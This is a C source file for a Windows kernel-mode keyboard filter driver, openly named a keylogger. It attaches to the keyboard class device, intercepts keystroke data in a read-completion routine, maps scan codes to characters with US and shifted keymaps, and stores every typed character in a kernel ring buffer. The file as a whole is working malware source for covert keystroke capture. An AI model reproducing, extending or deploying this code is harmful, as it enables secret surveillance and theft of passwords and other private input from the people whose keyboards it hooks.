#include "keyLogger.h"





PDEVICE_OBJECT g_KbdFilterDevice = NULL;
PDEVICE_OBJECT g_KbdLowerDevice = NULL;

static BOOLEAN leftShiftDown = FALSE;
static BOOLEAN rightShiftDown = FALSE;



volatile ULONG g_KeyLogIndex = 0;
__declspec(align(8)) CHAR g_KeyLogBuffer[MAX_KEYS_KEYLOGGER] = { 0 };



// Unshifted keymap (standard)
const CHAR kbd_US[128] = {
    0,  27, '1', '2', '3', '4', '5', '6', '7', '8', '9', '0', '-', '=', '\b',    // 0x00 - 0x0F
    '\t', 'q', 'w', 'e', 'r', 't', 'y', 'u', 'i', 'o', 'p', '[', ']', '\n',     // 0x10 - 0x1D
    0,   'a', 's', 'd', 'f', 'g', 'h', 'j', 'k', 'l', ';', '\'', '`', 0, '\\',  // 0x1E - 0x2B
    'z', 'x', 'c', 'v', 'b', 'n', 'm', ',', '.', '/', 0,   '*',  0,  ' ', 0,    // 0x2C - 0x39
    0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0,
    0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0
};

// Shifted keymap (when shift is pressed)
const CHAR kbd_US_shift[128] = {
    0,  27, '!', '@', '#', '$', '%', '^', '&', '*', '(', ')', '_', '+', '\b',   // 0x00 - 0x0F
    '\t', 'Q', 'W', 'E', 'R', 'T', 'Y', 'U', 'I', 'O', 'P', '{', '}', '\n',     // 0x10 - 0x1D
    0,   'A', 'S', 'D', 'F', 'G', 'H', 'J', 'K', 'L', ':', '"', '~', 0, '|',    // 0x1E - 0x2B
    'Z', 'X', 'C', 'V', 'B', 'N', 'M', '<', '>', '?', 0,   '*',  0,  ' ', 0,    // 0x2C - 0x39
    0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0,
    0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0
};



NTSTATUS AttachKeyboardFilter(PDRIVER_OBJECT DriverObject) {
    UNICODE_STRING kbdName;
    RtlInitUnicodeString(&kbdName, L"\\Device\\KeyboardClass1");

    NTSTATUS status = IoCreateDevice(
        DriverObject, 0, NULL, FILE_DEVICE_KEYBOARD, 0, FALSE, &g_KbdFilterDevice);
    if (!NT_SUCCESS(status)) return status;

    status = IoAttachDevice(g_KbdFilterDevice, &kbdName, &g_KbdLowerDevice);
    if (!NT_SUCCESS(status)) {
        IoDeleteDevice(g_KbdFilterDevice);
        return status;
    }


    g_KbdFilterDevice->Flags |= DO_BUFFERED_IO;
    g_KbdFilterDevice->Flags &= ~DO_DEVICE_INITIALIZING;
    DbgPrint("[+]kbd device attached successfully\n");

    return STATUS_SUCCESS;
}






NTSTATUS KbdReadCompletion(PDEVICE_OBJECT DeviceObject, PIRP Irp, PVOID Context) {
    UNREFERENCED_PARAMETER(DeviceObject);
    UNREFERENCED_PARAMETER(Context);
    if (g_Unloading)
    {
        return STATUS_SUCCESS;
    }



    if (NT_SUCCESS(Irp->IoStatus.Status)) {
        ULONG count = (ULONG)Irp->IoStatus.Information / sizeof(KEYBOARD_INPUT_DATA);
        if (count > 0 && count < 256) {
            KEYBOARD_INPUT_DATA keys[256];
            RtlCopyMemory(keys, Irp->AssociatedIrp.SystemBuffer, count * sizeof(KEYBOARD_INPUT_DATA));

            for (ULONG i = 0; i < count; i++) {
                USHORT code = keys[i].MakeCode;
                USHORT flags = keys[i].Flags;

                // Track Shift key state
                if (code == SCAN_LEFT_SHIFT) {
                    leftShiftDown = !(flags & KEY_BREAK);
                    continue;
                }
                else if (code == SCAN_RIGHT_SHIFT) {
                    rightShiftDown = !(flags & KEY_BREAK);
                    continue;
                }

                if (flags == KEY_MAKE && code < sizeof(kbd_US)) {
                    BOOLEAN shift = leftShiftDown || rightShiftDown;
                    CHAR ch = shift ? kbd_US_shift[code] : kbd_US[code];

                    if (ch != 0) {
                        ULONG idx = g_KeyLogIndex % MAX_KEYS_KEYLOGGER;
                        g_KeyLogBuffer[idx] = ch;
                        InterlockedIncrement(&(LONG)g_KeyLogIndex);
                    }
                }
            }
        }
    }

    return STATUS_SUCCESS;
}






//NTSTATUS GetDriverObjectByDeviceName(PUNICODE_STRING DeviceName, PDRIVER_OBJECT* DriverObject) {
//
//    PFILE_OBJECT fileObject;
//    PDEVICE_OBJECT deviceObject;
//
//    NTSTATUS status = IoGetDeviceObjectPointer(DeviceName, FILE_READ_DATA, &fileObject, &deviceObject);
//    if (!NT_SUCCESS(status)) {
//        DbgPrint("Failed to get device pointer \n");
//        DriverObject = NULL;
//        return status;
//    }
//    *DriverObject = deviceObject->DriverObject;
//    ObDereferenceObject(fileObject);
//    return status;
//
//}